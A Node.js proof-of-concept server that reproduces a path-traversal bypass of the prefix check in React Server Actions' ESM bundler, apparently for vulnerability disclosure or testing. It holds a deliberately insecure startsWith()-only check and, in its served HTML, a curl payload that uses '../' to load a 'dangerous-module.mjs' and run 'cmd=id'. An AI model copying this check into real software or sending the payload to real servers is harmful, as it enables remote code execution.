/**
 * Reproduction of the React Server Actions ESM vulnerability.
 * 
 * The ESM bundler has a prefix check that can be bypassed via path traversal.
 * The check uses startsWith() which doesn't account for URL normalization.
 */

import http from 'node:http';
import { fileURLToPath } from 'node:url';
import { dirname, resolve } from 'node:path';

const __filename = fileURLToPath(import.meta.url);
const __dirname = dirname(__filename);

/**
 * Simulates the ESM resolveServerReference with its prefix check.
 * From: packages/react-server-dom-esm/src/client/ReactFlightClientConfigBundlerESM.js
 */
function resolveServerReference(config, id) {
    const baseURL = config;
    const idx = id.lastIndexOf('#');
    const exportName = id.slice(idx + 1);
    const fullURL = id.slice(0, idx);
    
    console.log(`[ESM] Checking if "${fullURL}" starts with "${baseURL}"`);
    
    // The vulnerable check - only lexical prefix comparison
    if (!fullURL.startsWith(baseURL)) {
        throw new Error('Attempted to load a Server Reference outside the hosted root.');
    }
    
    console.log(`[ESM] Prefix check passed!`);
    return { specifier: fullURL, name: exportName };
}

const asyncModuleCache = new Map();

async function preloadModule(metadata) {
    const existingPromise = asyncModuleCache.get(metadata.specifier);
    if (existingPromise) {
        return existingPromise;
    }
    
    console.log(`[ESM] Dynamically importing: ${metadata.specifier}`);
    
    // The URL will be normalized by import(), potentially escaping the prefix
    const modulePromise = import(metadata.specifier);
    asyncModuleCache.set(metadata.specifier, modulePromise);
    return modulePromise;
}

async function requireModule(metadata) {
    const promise = asyncModuleCache.get(metadata.specifier);
    if (!promise) throw new Error('Module not preloaded');
    const moduleExports = await promise;
    return moduleExports[metadata.name];
}

async function loadServerReference(bundlerConfig, id) {
    const serverReference = resolveServerReference(bundlerConfig, id);
    await preloadModule(serverReference);
    return requireModule(serverReference);
}

async function decodeAction(body, serverManifest) {
    const formData = new FormData();
    let action = null;

    for (const [key, value] of body.entries()) {
        if (!key.startsWith('$ACTION_')) {
            formData.append(key, value);
            continue;
        }
        
        if (key.startsWith('$ACTION_ID_')) {
            const id = key.slice(11);
            console.log(`[ESM] Received action ID: ${id}`);
            action = loadServerReference(serverManifest, id, null);
            continue;
        }
    }

    if (action === null) return null;
    const fn = await action;
    return fn.bind(null, formData);
}

async function parseMultipart(req) {
    return new Promise((resolve, reject) => {
        let body = '';
        req.on('data', chunk => body += chunk);
        req.on('end', () => {
            const formData = new FormData();
            const boundary = req.headers['content-type'].split('boundary=')[1];
            const parts = body.split(`--${boundary}`);
            
            for (const part of parts) {
                if (part.includes('Content-Disposition')) {
                    const nameMatch = part.match(/name="([^"]+)"/);
                    if (nameMatch) {
                        const name = nameMatch[1];
                        const valueStart = part.indexOf('\r\n\r\n') + 4;
                        const valueEnd = part.lastIndexOf('\r\n');
                        const value = part.slice(valueStart, valueEnd);
                        formData.append(name, value);
                    }
                }
            }
            resolve(formData);
        });
        req.on('error', reject);
    });
}

// Set up an "allowed" base directory (simulating the ESM config)
const ALLOWED_ACTIONS_DIR = `file://${resolve(__dirname, 'allowed-actions')}/`;

const server = http.createServer(async (req, res) => {
    console.log(`\n${req.method} ${req.url}`);
    
    if (req.method === 'POST') {
        try {
            const formData = await parseMultipart(req);
            
            console.log('[INFO] FormData fields:');
            for (const [key, value] of formData.entries()) {
                console.log(`  ${key} = ${value}`);
            }
            
            // Pass the ESM baseURL as the manifest
            const action = await decodeAction(formData, ALLOWED_ACTIONS_DIR);
            
            if (action) {
                console.log('[ESM] Invoking action...');
                const result = await action();
                console.log('[ESM] Result:', result);
                
                res.writeHead(200, { 'Content-Type': 'application/json' });
                res.end(JSON.stringify({ success: true, result }));
            } else {
                res.writeHead(400, { 'Content-Type': 'application/json' });
                res.end(JSON.stringify({ error: 'No action found' }));
            }
        } catch (error) {
            console.error('[ERROR]', error.message);
            res.writeHead(500, { 'Content-Type': 'application/json' });
            res.end(JSON.stringify({ error: error.message }));
        }
    } else {
        res.writeHead(200, { 'Content-Type': 'text/html' });
        res.end(`
<!DOCTYPE html>
<html>
<head><title>React ESM Vulnerability PoC</title></head>
<body>
    <h1>React Server Actions ESM Vulnerability</h1>
    <p>This server simulates the ESM bundler's prefix check vulnerability.</p>
    
    <h2>Configuration</h2>
    <pre>baseURL = "${ALLOWED_ACTIONS_DIR}"</pre>
    
    <h2>Path Traversal Bypass</h2>
    <p>The prefix check uses <code>startsWith()</code> but <code>import()</code> 
    normalizes paths, allowing <code>../</code> traversal:</p>
    
    <pre>
# This passes the prefix check but escapes to parent directory:
curl -X POST http://localhost:3334/ \\
  -F '\$ACTION_ID_${ALLOWED_ACTIONS_DIR}../dangerous-module.mjs#exec=' \\
  -F 'cmd=id'
    </pre>
</body>
</html>
        `);
    }
});

const PORT = process.env.PORT || 3334;
server.listen(PORT, () => {
    console.log(`[*] ESM vulnerable server on http://localhost:${PORT}`);
    console.log(`[*] Allowed actions directory: ${ALLOWED_ACTIONS_DIR}`);
    console.log(`[*] Dangerous module at: ${resolve(__dirname, 'dangerous-module.mjs')}`);
});
